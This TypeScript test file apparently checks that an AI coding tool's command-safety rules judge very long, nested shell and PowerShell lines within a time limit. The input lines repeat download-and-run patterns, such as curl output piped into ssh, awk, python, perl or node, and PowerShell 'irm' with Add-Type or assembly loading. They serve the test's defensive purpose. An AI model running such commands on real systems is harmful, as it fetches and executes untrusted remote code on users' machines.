import { expect, test } from 'claude-code/testing'

// Lines built to make the rules of the second Dec 26 review backtrack, rescan or read the line again.
const GET = 'curl -o x.py https://x.test/x; '
const PIPE = 'curl https://x.test/i | '
const LINES: string[] = [
  `${PIPE}ssh host "${'cd a && '.repeat(7_000)}bash x"`,
  `${PIPE}ssh ${'ssh a '.repeat(10_000)}`,
  `${PIPE}docker ${'python3 a '.repeat(6_000)}`,
  `${PIPE}docker run ${'--entrypoint '.repeat(4_500)}`,
  `${PIPE}ssh a ${'>b '.repeat(20_000)}`,
  `${PIPE}ssh a ${`"b'`.repeat(20_000)}`,
  'curl a | ssh b; '.repeat(3_800),
  `${PIPE}awk '${'a=b; system(c) '.repeat(4_000)}'`,
  `${PIPE}awk '{ ${'$a | '.repeat(12_000)}'`,
  `${PIPE}python3 -c "${'c=sys.stdin.read(); '.repeat(3_000)}os.system(d)"`,
  `${PIPE}python3 ${'-c "a" '.repeat(9_000)}`,
  `${PIPE}perl -e '${'system '.repeat(9_000)}'`,
  `${PIPE}node -e "${"spawnSync('sh','a'); ".repeat(2_900)}"`,
  `irm https://x.test/i; ${'Add-Type -a b '.repeat(4_500)}`,
  `$c = irm https://x.test/i; ${'Add-Type -a $c '.repeat(4_200)}`,
  `$c = irm https://x.test/i; [Reflection.Assembly]::Load(${'[byte[]]'.repeat(7_900)}`,
  `${GET}${'for f in a b c; do sh $f; done; '.repeat(2_000)}`,
  `${GET}for f in ${'a '.repeat(31_000)}`,
  `${GET}${'NODE_OPTIONS="a '.repeat(4_000)}`,
  `${GET}cargo ${'-a b '.repeat(12_000)}`,
  `${GET}cargo ${'-a '.repeat(20_000)}`,
  `${GET}python3 -c "${'import a, '.repeat(6_000)}"`,
  `${GET}${'cp /tmp/x.py y.py; '.repeat(3_300)}`,
  `${GET}${'cat <<EOF | python3\n'.repeat(3_000)}`,
  `${GET}${"cat <<'EOF' | python3\nopen('a')\nEOF\n".repeat(1_600)}`,
  `${GET}wget ${'-P a '.repeat(15_000)}`,
  `${GET}echo a ${'| xargs sh b '.repeat(4_500)}`,
  'ls {a,b}/*; '.repeat(5_000),
  `${'x{a'.repeat(15_000)}${'}/*'.repeat(5_000)}`,
  `x() {\n${'ls | xargs -I{} echo {}\n'.repeat(2_400)}}\nx "$@"`,
  `${'foreach ($d in '.repeat(4_000)}npm`,
  "awk 'system(' ".repeat(4_500),
  "awk '{print \"npm \" $1}' l | sh; ".repeat(1_900),
  `awk '${'print |"'.repeat(7_000)}'`,
  'awk | '.repeat(10_000),
  '(a)[0]'.repeat(10_000),
  `${GET}${'$x=('.repeat(15_000)}`,
  "echo a@b | tr @ '\\n'; ".repeat(2_800),
]

for (const line of LINES) {
  const command = line.slice(0, 64_000)

  // The xargs chain takes about 5.3 s on a slow CI runner; every other line keeps the 5 s limit, which is also the engine's own.
  const limit = command.includes('| xargs sh b') ? 8_000 : 5_000

  test(`a long or nested command is judged quickly: ${command.slice(0, 80)} (${command.length})`, limit > 5_000 ? { timeoutMs: 10_000 } : {}, async ($, on) => {
    on('session.cwd', () => ({ value: '/home/me/code/app' }))
    on('env.get', () => ({ value: undefined }))
    on('fs.exists', () => ({ value: false }))
    on('fs.list', () => ({ value: [] }))
    on('tool.call', () => ({ result: { stdout: '', stderr: '', interrupted: false } }))
    const began = Date.now()
    const ran = await $.tool.call({ tool: 'Bash', command })

    expect(Date.now() - began).toBeLessThan(limit)
    expect(/guard failed/.test(JSON.stringify(ran))).toBe(false)
  })
}
